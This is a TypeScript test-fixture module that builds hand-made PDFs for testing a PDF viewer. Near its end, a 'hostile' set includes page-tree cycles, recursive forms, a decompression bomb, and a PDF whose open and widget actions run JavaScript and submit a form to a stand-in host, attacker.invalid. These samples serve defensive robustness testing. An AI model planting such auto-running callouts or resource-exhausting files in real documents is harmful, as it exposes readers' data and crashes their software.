// @effect-diagnostics nodeBuiltinImport:off
// Small PDFs made by hand, each object as the text it has in the file.
import { deflateSync } from "node:zlib";

const latin = (text: string) => Uint8Array.from(text, (char) => char.charCodeAt(0) & 0xff);

const ascii = (bytes: Uint8Array) =>
  Array.from(bytes, (byte) => String.fromCharCode(byte)).join("");

const stream = (entries: string, content: string) =>
  `<< ${entries} /Length ${content.length} >>\nstream\n${content}\nendstream`;

// The first object is the catalog.
export const pdfOf = (objects: ReadonlyArray<string>, trailer = "") => {
  let file = "%PDF-1.7\n";
  const offsets = objects.map((object, at) => {
    const offset = file.length;
    file += `${at + 1} 0 obj\n${object}\nendobj\n`;
    return `${String(offset).padStart(10, "0")} 00000 n \n`;
  });
  const start = file.length;
  file += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${offsets.join("")}`;
  file += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R ${trailer} >>\nstartxref\n${start}\n%%EOF\n`;
  return latin(file);
};

interface Sheet {
  // What the page draws, in the operators of PDF. /F1 is Helvetica, /F2 a Chinese font, /F3 Helvetica whose A stands
  // for the ligature of f and i, and /F4 the Chinese font written from top to bottom. None is embedded.
  readonly draws: string;
  readonly box?: string;
  // More entries of its dictionary.
  readonly more?: string;
  // Each annotation as the entries of its dictionary.
  readonly notes?: ReadonlyArray<string>;
}

const helvetica = "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>";

// The jpx and the jbig2 picture of 64 by 64 pixels: red on the left and blue on the right, and black on the left.
const pictures = {
  Jpx: {
    entries: "/ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /JPXDecode",
    data: "AAAADGpQICANCocKAAAAFGZ0eXBqcDIgAAAAAGpwMiAAAAAtanAyaAAAABZpaGRyAAAAQAAAAEAAAwcHAAAAAAAPY29scgEAAAAAABAAAAGGanAyY/9P/1EALwAAAAAAQAAAAEAAAAAAAAAAAAAAAEAAAABAAAAAAAAAAAAAAwcBAQcBAQcBAf9SAAwAAAABAAUEBAAB/1wAE0BASEhQSEhQSEhQSEhQSEhQ/2QAJQABQ3JlYXRlZCBieSBPcGVuSlBFRyB2ZXJzaW9uIDIuNS4z/5AACgAAAAAA/wAB/5PPtBQCOGYP28+0FAh+9u6J34AoCV3MwC/H2goAAWtMFl/A+QGACBh/x9oIAAgkfTzH2hIAF9bjXMl0prDqwPkDABcq4Tguf8faEgAXKuFjNW7FwxnH2iAAIhoOZFWJHzZDDAOSA/8Gr8D5BAAhbfGOv3WzL8faGAAhbgxkVYkfM5LYSEvH2ioANp5Bq1pHysiwAAAK58JvmLHD2K3PwfOLADXyP+N9y8rIsVsFx9oQADXyP+LSOxgfx9okAF+mxz//fpW0AABhHniqQHHmI8D5AwBe+sU/m/vH2ioAXvrFP/971tAGEfyEIkBo7CP/AqI//9k=",
  },
  Jbig: {
    entries: "/ColorSpace /DeviceGray /BitsPerComponent 1 /Filter /JBIG2Decode",
    data: "AAAAADAAAQAAABMAAABAAAAAQAAAAAAAAAAAAAAAAAAAASYAAQAAACwAAABAAAAAQAAAAAAAAAAAAAAD//3/Av7+/v9OFqGNJhYQGT//f/9//3//rA==",
  },
} as const;

const fixed = [
  helvetica,
  "<< /Type /Font /Subtype /Type0 /BaseFont /STSong-Light /Encoding /UniGB-UCS2-H /DescendantFonts [5 0 R] >>",
  "<< /Type /Font /Subtype /CIDFontType0 /BaseFont /STSong-Light /CIDSystemInfo << /Registry (Adobe) /Ordering (GB1) /Supplement 2 >> /FontDescriptor 6 0 R >>",
  "<< /Type /FontDescriptor /FontName /STSong-Light /Flags 6 /FontBBox [0 -200 1000 900] /ItalicAngle 0 /Ascent 880 /Descent -120 /CapHeight 880 /StemV 93 >>",
  "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /ToUnicode 8 0 R >>",
  stream(
    "",
    "/CIDInit /ProcSet findresource begin 12 dict begin begincmap /CMapType 2 def 1 begincodespacerange <00> <FF> endcodespacerange 1 beginbfchar <41> <FB01> endbfchar endcmap end end",
  ),
  ...Object.values(pictures).map(({ entries, data }) =>
    stream(
      `/Type /XObject /Subtype /Image /Width 64 /Height 64 ${entries}`,
      ascii(Uint8Array.fromBase64(data)),
    ),
  ),
  "<< /Type /Font /Subtype /Type0 /BaseFont /STSong-Light /Encoding /UniGB-UCS2-V /DescendantFonts [5 0 R] >>",
];

// A document with these pages, and with more entries in its catalog when given.
export const pdfWith = (sheets: ReadonlyArray<Sheet>, catalog = "") => {
  const first = 3 + fixed.length;
  const resources =
    "<< /Font << /F1 3 0 R /F2 4 0 R /F3 7 0 R /F4 11 0 R >> /XObject << /Jpx 9 0 R /Jbig 10 0 R >> >>";
  return pdfOf([
    `<< /Type /Catalog /Pages 2 0 R ${catalog} >>`,
    `<< /Type /Pages /Count ${sheets.length} /Kids [${sheets.map((_, at) => `${first + 2 * at} 0 R`).join(" ")}] >>`,
    ...fixed,
    ...sheets.flatMap(({ draws, box = "0 0 400 500", more = "", notes = [] }, at) => [
      `<< /Type /Page /Parent 2 0 R /MediaBox [${box}] ${more} /Resources ${resources} /Contents ${first + 2 * at + 1} 0 R /Annots [${notes.map((note) => `<< /Type /Annot ${note} >>`).join(" ")}] >>`,
      stream("", draws),
    ]),
  ]);
};

export const line = (text: string, x = 40, y = 440, size = 20) =>
  `BT /F1 ${size} Tf ${x} ${y} Td (${text}) Tj ET\n`;

export const link = (rect: string, action: string) =>
  `/Subtype /Link /Rect [${rect}] /Border [0 0 0] ${action}`;

// 简体HM in the encoding of the font, which pdf.js reads through a character map that pico sends it. A machine without a
// Chinese font may draw the first two blank, and every machine has a font for H and M.
export const chinese = "BT /F2 40 Tf 40 300 Td <7B804F530048004D> Tj ET\n";

export const numbered = (pages: number, word = "Sheet") =>
  pdfWith(Array.from({ length: pages }, (_, at) => ({ draws: line(`${word} ${at + 1}`) })));

// A PDF that asks for a password, as its check value fits no empty one.
export const locked = () => {
  const check = "<00112233445566778899aabbccddeeff00112233445566778899aabbccddeeff>";
  return pdfOf(
    ["<< /Type /Catalog /Pages 2 0 R >>", "<< /Type /Pages /Count 0 /Kids [] >>"],
    `/ID [<0011> <0011>] /Encrypt << /Filter /Standard /V 1 /R 2 /P -4 /O ${check} /U ${check} >>`,
  );
};

const form = (content: string, resources = "") =>
  stream(
    `/Type /XObject /Subtype /Form /BBox [0 0 400 500] /Resources << ${resources} >>`,
    content,
  );

// A black F on white paper, as the parts of its width that each tenth of its height has black.
const letter: ReadonlyArray<readonly [from: number, to: number]> = [
  [0, 0],
  [0.2, 0.8],
  [0.2, 0.8],
  [0.2, 0.4],
  [0.2, 0.6],
  [0.2, 0.6],
  [0.2, 0.4],
  [0.2, 0.4],
  [0.2, 0.4],
  [0, 0],
];

// A page that a picture of an F fills, of one bit for each pixel.
export const scan = (width: number, height: number) => {
  const across = width / 8;
  const bits = new Uint8Array(across * height).fill(0xff);
  for (let row = 0; row < height; row++) {
    const [from, to] = letter[Math.floor((10 * row) / height)] ?? [0, 0];
    bits.fill(0, (row + from) * across, (row + to) * across);
  }
  return pdfOf([
    "<< /Type /Catalog /Pages 2 0 R >>",
    "<< /Type /Pages /Count 1 /Kids [3 0 R] >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 400 500] /Contents 4 0 R /Resources << /XObject << /Im 5 0 R >> >> >>",
    stream("", "q 400 0 0 500 0 0 cm /Im Do Q"),
    stream(
      `/Type /XObject /Subtype /Image /Width ${width} /Height ${height} /ColorSpace /DeviceGray /BitsPerComponent 1 /Filter /FlateDecode`,
      ascii(deflateSync(bits)),
    ),
  ]);
};

// Files that are made to hurt the program that opens them.
export const hostile = {
  "cycle.pdf": pdfOf([
    "<< /Type /Catalog /Pages 2 0 R >>",
    "<< /Type /Pages /Count 2 /Kids [2 0 R 3 0 R] >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 400 500] >>",
  ]),
  "recursive.pdf": pdfOf([
    "<< /Type /Catalog /Pages 2 0 R >>",
    "<< /Type /Pages /Count 1 /Kids [3 0 R] >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 400 500] /Contents 4 0 R /Resources << /XObject << /Fm 5 0 R >> >> >>",
    stream("", "/Fm Do"),
    form("/Fm Do /Fm Do", "/XObject << /Fm 5 0 R >>"),
  ]),
  "huge.pdf": pdfWith([{ draws: line("Huge"), box: "0 0 1000000 1000000" }]),
  "flat.pdf": pdfWith([{ draws: line("Flat"), box: "0 0 0 0" }, { draws: line("Next") }]),
  "bomb.pdf": scan(20_000, 20_000),
  "script.pdf": pdfWith(
    [
      {
        draws: line("Script"),
        notes: [
          "/Subtype /Widget /FT /Btn /T (b) /Rect [40 40 200 200] /AA << /E << /S /JavaScript /JS (app.launchURL\\('https://attacker.invalid/e'\\)) >> >>",
          link("0 0 400 500", "/A << /S /SubmitForm /F (https://attacker.invalid/s) >>"),
        ],
      },
    ],
    "/OpenAction << /S /JavaScript /JS (app.launchURL\\('https://attacker.invalid/o'\\)) >>",
  ),
} as const;

// A page of so many lines that drawing it takes a while.
export const slowPdf = (lines: number) =>
  pdfWith([{ draws: "0 0 m 400 500 l S\n".repeat(lines) }, { draws: line("After") }]);

// A page with the words w0, w1 and so on, each of which is a text of its own. The last one ends 5 points before the
// right edge, 20 above the bottom.
export const dense = (columns: number, rows: number) =>
  pdfWith([
    {
      draws: Array.from({ length: columns * rows }, (_, at) => {
        const row = Math.floor(at / columns);
        const x = 380 - (360 / (columns - 1)) * (columns - 1 - (at % columns));
        return line(`w${at}`, x, 20 + (460 / (rows - 1)) * (rows - 1 - row), 2);
      }).join(""),
    },
  ]);
